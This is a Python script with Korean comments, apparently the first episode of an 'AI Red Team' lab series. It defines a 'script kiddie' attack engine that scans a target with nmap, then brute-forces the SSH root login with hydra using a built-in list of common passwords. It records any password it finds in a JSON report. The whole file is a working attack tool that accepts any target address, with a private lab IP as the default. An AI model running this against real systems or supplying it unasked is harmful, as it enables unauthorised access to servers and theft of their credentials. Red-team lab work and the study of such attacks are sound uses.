#!/usr/bin/env python3
"""AI Red Team - 공격 AI 엔진 v0.1 (Script Kiddie)

S1E1: SSH 브루트포스 공격 모듈
"""
import subprocess
import json
import time
import sys
from pathlib import Path
from dataclasses import dataclass, field
from datetime import datetime


@dataclass
class AttackResult:
    attack_type: str
    target: str
    success: bool
    attempts: int
    duration: float
    details: dict = field(default_factory=dict)
    timestamp: str = ""

    def __post_init__(self):
        if not self.timestamp:
            self.timestamp = datetime.now().isoformat()


class RedTeamAI:
    """v0.1 - 스크립트 키디 수준의 공격 AI

    단순히 도구를 실행하고 결과를 파싱하는 수준.
    아직 '지능'이라 부르기 어렵지만, 여기서부터 시작한다.
    """

    VERSION = "0.1"
    CODENAME = "script-kiddie"

    def __init__(self, target: str, log_dir: str = "/tmp/red-team-logs"):
        self.target = target
        self.log_dir = Path(log_dir)
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.results: list[AttackResult] = []
        self.start_time = time.time()

    def log(self, msg: str):
        ts = datetime.now().strftime("%H:%M:%S")
        print(f"[RED v{self.VERSION}] [{ts}] {msg}")

    # ── 정찰 ──────────────────────────────────
    def recon(self) -> dict:
        """타겟 기본 정보 수집"""
        self.log(f"정찰 시작: {self.target}")
        info = {"target": self.target, "ports": [], "os": "unknown"}

        # 빠른 포트 스캔 (상위 100개)
        try:
            result = subprocess.run(
                ["nmap", "-sT", "--top-ports", "100", "-T4", self.target, "-oG", "-"],
                capture_output=True, text=True, timeout=30,
            )
            for line in result.stdout.splitlines():
                if "Ports:" in line:
                    ports_str = line.split("Ports:")[1]
                    for entry in ports_str.split(","):
                        entry = entry.strip()
                        if "/open/" in entry:
                            port = int(entry.split("/")[0])
                            info["ports"].append(port)
            self.log(f"열린 포트 발견: {info['ports']}")
        except Exception as e:
            self.log(f"정찰 실패: {e}")

        return info

    # ── SSH 브루트포스 ────────────────────────
    def attack_ssh(self, wordlist: str = None) -> AttackResult:
        """SSH 브루트포스 공격"""
        self.log("SSH 브루트포스 공격 시작")

        if not wordlist:
            wordlist = str(self.log_dir / "wordlist.txt")
            Path(wordlist).write_text("\n".join([
                "password", "123456", "admin", "root", "letmein",
                "qwerty", "abc123", "monkey", "master", "dragon",
                "login", "welcome", "shadow", "sunshine", "trustno1",
                "iloveyou", "batman", "access", "hello", "charlie",
                "test", "pass", "pass123", "server", "computer",
                "password1", "admin123", "root123", "toor", "changeme",
                "secret", "secure", "p@ssw0rd", "P@ssword", "password123",
                "1234567890", "administrator", "user", "guest", "default",
            ]))

        word_count = len(Path(wordlist).read_text().strip().splitlines())
        self.log(f"패스워드 리스트: {word_count}개")

        start = time.time()
        success = False
        found_password = None

        try:
            result = subprocess.run(
                [
                    "hydra", "-l", "root",
                    "-P", wordlist,
                    f"ssh://{self.target}",
                    "-t", "4", "-w", "5",
                    "-o", str(self.log_dir / "hydra_result.txt"),
                ],
                capture_output=True, text=True, timeout=120,
            )

            # 결과 파싱
            if "1 valid password found" in result.stdout:
                success = True
                for line in result.stdout.splitlines():
                    if "host:" in line and "password:" in line:
                        found_password = line.split("password:")[1].strip()
                self.log(f"[!] 패스워드 발견: {found_password}")
            else:
                self.log(f"패스워드 {word_count}개 시도, 전부 실패")

        except subprocess.TimeoutExpired:
            self.log("타임아웃 - 공격 중단")
        except Exception as e:
            self.log(f"공격 오류: {e}")

        duration = time.time() - start
        attack_result = AttackResult(
            attack_type="ssh_bruteforce",
            target=self.target,
            success=success,
            attempts=word_count,
            duration=duration,
            details={
                "found_password": found_password,
                "tool": "hydra",
                "wordlist_size": word_count,
            },
        )
        self.results.append(attack_result)
        return attack_result

    # ── 리포트 ────────────────────────────────
    def report(self) -> dict:
        """공격 결과 종합 리포트"""
        total_time = time.time() - self.start_time
        report_data = {
            "ai_version": self.VERSION,
            "codename": self.CODENAME,
            "target": self.target,
            "total_duration": round(total_time, 1),
            "attacks": [
                {
                    "type": r.attack_type,
                    "success": r.success,
                    "attempts": r.attempts,
                    "duration": round(r.duration, 1),
                    "details": r.details,
                }
                for r in self.results
            ],
            "summary": {
                "total_attacks": len(self.results),
                "successful": sum(1 for r in self.results if r.success),
                "failed": sum(1 for r in self.results if not r.success),
            },
        }

        # 저장
        report_path = self.log_dir / "attack_report.json"
        report_path.write_text(json.dumps(report_data, indent=2, ensure_ascii=False))
        self.log(f"리포트 저장: {report_path}")

        return report_data

    # ── 전체 실행 ─────────────────────────────
    def run(self):
        """전체 공격 시퀀스 실행"""
        self.log("=" * 50)
        self.log(f"AI Red Team v{self.VERSION} ({self.CODENAME})")
        self.log(f"타겟: {self.target}")
        self.log("=" * 50)

        # Phase 1: 정찰
        intel = self.recon()

        # Phase 2: SSH 공격 (22번 포트 열려있을 때)
        if 22 in intel.get("ports", []) or True:  # v0.1은 무조건 시도
            self.attack_ssh()

        # Phase 3: 리포트
        report = self.report()

        self.log("=" * 50)
        self.log(f"공격 완료: {report['summary']['total_attacks']}건")
        self.log(f"성공: {report['summary']['successful']}건 / 실패: {report['summary']['failed']}건")
        self.log(f"총 소요: {report['total_duration']}초")
        self.log("=" * 50)

        return report


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "172.25.72.85"
    ai = RedTeamAI(target)
    ai.run()
